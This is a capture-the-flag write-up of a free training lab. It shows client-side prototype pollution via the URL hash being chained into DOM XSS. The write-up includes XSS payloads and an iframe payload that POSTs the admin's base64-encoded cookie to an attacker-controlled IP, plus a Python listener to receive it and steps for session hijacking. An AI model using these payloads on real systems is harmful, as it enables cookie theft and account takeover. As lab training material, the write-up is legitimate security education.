# FREE Challenge Lab: Polution (Easy) - (DOM XSS via Prototype Polution) - From HackSmarter.org

> Free Machine URL: https://www.hacksmarter.org/courses/1de73367-b278-41ba-a63c-83c2d510621c
> Machine name: **polution**
> Vulnerability class: **Client-side Prototype Pollution → DOM XSS**

---

## Summary

This challenge machine demonstrates how **client-side prototype pollution** in a JavaScript application can be chained into a **DOM-based XSS** vulnerability. By polluting a prototype property via the URL hash, attacker-controlled JavaScript is executed when the polluted property is later sent via email to the admin.

---

## Recon

### Port Scan

```bash
nmap -sS -p- -v 10.1.77.128
```

![Nmap scan](images/nmap.png)

Relevant services identified:

- **22/tcp** – OpenSSH
- **3000/tcp** – HTTP (Node.js / Express)

---

## Web Application Overview

The application is accessible at:

```
http://10.1.77.128:3000
```

![Login page](images/login.png)

After authenticating with the provided lab credentials, the following features
were available:

- Dashboard
- Audit Logs
- Webmail
- Incident Response (admin-only)

![Portal page](images/site.png)

---

## Identifying Prototype Pollution

Using **Burp Suite DOM Invader**

Using Burp's built-in browser.

![Burp DOM invader](images/burpsuite_openbrowser.png)

Click on the Burp Suite plugin, enable DOM Invader, and the prototype pollution option.

![Burp DOM invader2](images/burpsuite_DOMinvader.png)

![Burp DOM invader3](images/burpsuite_enable_hash_injection.png)

Open the browser DevTools panel, go to the DOM Invader tab, then reload the page.

![DevTools](images/browser_devtools_DOMinvader.png)

Click on the DOM Invader plugin and click Reload.

![DOMinvader](images/DOMinvader_reload.png)

DOM Invader identified two prototype pollution vectors in the hash property.

![DOM Invader2](images/DOMinvader_scan.png)

This confirms the application was vulnerable to **client-side prototype pollution**.

---

## Exploitation

### Testing locally

Goal is to find a XSS payload that will trigger using the hash property.

In DOM invader, click on scan for gadgets.
A new tab will open for each finding, allow it to complete the scan.

![Scan for gadgets](images/scanforgadgets.png)

When the scan is complete, open the DevTools panel in the same tab as the scan, then go to the DOM Invader tab.

![Exploit1](images/DOMinvader_exploit.png)

Click on exploit.
Burp Suite will open a new tab with the POC XSS payload.

![Exploit2](images/scan_tab_1.png)

The following payload was injected via the URL hash:

```text
#constructor.prototype.renderedCallback='<img src onerror=alert(1)>'
```

Full example:

```text
http://10.1.77.128:3000/dashboard#constructor.prototype.renderedCallback=%27%3Cimg%20src%20onerror%3Dalert(1)%3E
```

This payload seemed to fail so I changed it to a basic alert(1) and that triggered successfully.

```text
http://10.1.77.128:3000/dashboard#constructor.prototype.renderedCallback=<script>alert(1)</script>
```

![Exploit3](images/xss_test.png)

Now I needed to convert this payload to something that will send me the cookie back when the admin views my link.

I looked online and tested a few different XSS payloads, using iframe works.

![Exploit4](images/iframe_payload.png)

![Exploit5](images/crafting_payload.png)

## Privilege Escalation via Admin Interaction

The application includes a **Webmail** feature that sends messages to an
administrator account.

We need to craft a payload that will send us the admin's cookie when the link is opened. We already tested using the iframe XSS payload, now we just need to combine the JavaScript to send us the cookie information.

```text
http://10.1.77.128:3000/dashboard#constructor.prototype.renderedCallback=%22%27%3E%3Ciframe%20srcdoc='%3Cscript%3Efetch(%22http://10.200.26.193/iframe-srcdoc-post%22,{method:%22POST%22,body:btoa(parent.document.cookie),mode:%22no-cors%22})%3C/script%3E'%3E%3C/iframe%3E
```

Now we need something to receive the data.

server.py

```python
from http.server import BaseHTTPRequestHandler, HTTPServer

class Handler(BaseHTTPRequestHandler):
    def do_POST(self):
        length = int(self.headers.get('Content-Length', 0))
        body = self.rfile.read(length)

        print("=== POST RECEIVED ===")
        print(f"Path: {self.path}")
        print(f"Headers:\n{self.headers}")
        print(f"Body:\n{body.decode(errors='ignore')}")
        print("=====================")

        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"OK")

    # silence default logging
    def log_message(self, format, *args):
        return

if __name__ == "__main__":
    server = HTTPServer(("0.0.0.0", 80), Handler)
    print("Listening on http://0.0.0.0:80")
    server.serve_forever()
```

We setup our server on port 80 and send the payload through the "Webmail" page to the admin.

```bash
python3 server.py
```

![Webmail](images/send_message_to_admin.png)

We receive the admin's cookie

![pwned](images/pwned.png)

Now we replace our cookie with the new values, refresh the browser, and now we have access to "incident Response" which was only available to the admin.

---

## Flag

The admin-only page revealed the flag:

![Flag](images/flag.png)

---

## Notes

Shout out to Tyler Ramsbey from Hacksmarter.org for putting these out for free.
